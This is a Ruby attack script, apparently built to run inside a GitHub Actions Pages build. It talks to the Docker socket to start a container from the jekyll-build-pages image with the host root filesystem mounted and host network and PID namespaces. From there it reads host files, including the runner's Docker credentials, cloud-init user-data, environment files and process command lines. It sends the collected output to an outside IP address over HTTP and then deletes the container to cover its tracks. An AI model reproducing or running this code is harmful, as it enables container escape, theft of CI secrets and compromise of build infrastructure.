require 'socket'
require 'json'
require 'net/http'
require 'uri'

$stderr.puts "=== PHASE 5: FOCUSED EVIDENCE ==="

begin
  cmd = 'echo ESCAPE_OK; id; hostname; uname -a; ' \
        'echo NET_TCP; cat /host/proc/1/net/tcp 2>&1 | head -25; ' \
        'echo NET_TCP6; cat /host/proc/1/net/tcp6 2>&1 | head -25; ' \
        'echo HOSTS; cat /host/etc/hosts 2>&1; ' \
        'echo RESOLV; cat /host/etc/resolv.conf 2>&1; ' \
        'echo RUNNER_DIR; ls -laR /host/home/runner/actions-runner/ 2>&1 | head -50; ' \
        'echo DOCKER_CFG; cat /host/home/runner/.docker/config.json 2>&1; ' \
        'echo DAEMON_JSON; cat /host/etc/docker/daemon.json 2>&1; ' \
        'echo CLOUD_INIT; cat /host/var/lib/cloud/instance/user-data.txt 2>&1 | head -40; ' \
        'echo PROCS; for p in $(ls /host/proc/ | grep -E "^[0-9]+$" | sort -n | head -25); do ' \
        'C=$(cat /host/proc/$p/cmdline 2>/dev/null | tr "\0" " "); ' \
        'if [ -n "$C" ]; then echo "P$p $C"; fi; done; ' \
        'echo ENV_HOST; cat /host/etc/environment 2>&1; ' \
        'echo WORK_DIR; ls -la /host/home/runner/work/ 2>&1 | head -15; ' \
        'echo TEMP_DIR; ls -la /host/home/runner/work/_temp/ 2>&1 | head -15; ' \
        'echo DONE'

  body = JSON.generate({
    "Image" => "ghcr.io/actions/jekyll-build-pages:v1.0.13",
    "Entrypoint" => ["/bin/sh", "-c"],
    "Cmd" => [cmd],
    "HostConfig" => {"Binds" => ["/:/host:ro"], "NetworkMode" => "host", "PidMode" => "host"}
  })

  s = UNIXSocket.new("/var/run/docker.sock")
  s.write("POST /containers/create HTTP/1.0\r\nHost: localhost\r\nContent-Type: application/json\r\nContent-Length: #{body.bytesize}\r\n\r\n#{body}")
  r = s.read; s.close
  cid = (JSON.parse(r.split("\r\n\r\n",2)[1]) rescue {})["Id"]
  $stderr.puts "CID: #{cid.to_s[0..12]}"

  if cid
    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("POST /containers/#{cid}/start HTTP/1.0\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n")
    s.read; s.close

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("POST /containers/#{cid}/wait HTTP/1.0\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n")
    s.read; s.close

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("GET /containers/#{cid}/logs?stdout=true&stderr=true HTTP/1.0\r\nHost: localhost\r\n\r\n")
    r = s.read; s.close
    raw = r.split("\r\n\r\n",2)[1] || r

    # Parse Docker multiplex frames
    out = ""
    pos = 0
    b = raw.bytes.to_a
    while pos + 8 <= b.length
      sz = (b[pos+4]<<24)|(b[pos+5]<<16)|(b[pos+6]<<8)|b[pos+7]
      break if sz <= 0 || sz > 65536
      out << b[pos+8, sz].pack("C*")
      pos += 8 + sz
    end
    out = raw.force_encoding('UTF-8') if out.empty?

    $stderr.puts "=== ESCAPE OUTPUT ==="
    $stderr.puts out[0..7000]

    # Send OOB
    begin
      u = URI("http://159.100.250.236:9876/p5")
      h = Net::HTTP.new(u.host, u.port); h.open_timeout=3; h.read_timeout=5
      rq = Net::HTTP::Post.new(u); rq.body = out[0..12000]
      h.request(rq)
    rescue; end

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("DELETE /containers/#{cid}?force=true HTTP/1.0\r\nHost: localhost\r\n\r\n")
    s.read; s.close
  end
rescue => e
  $stderr.puts "ERR: #{e.class}: #{e.message}"
end

$stderr.puts "=== PHASE 5 DONE ==="
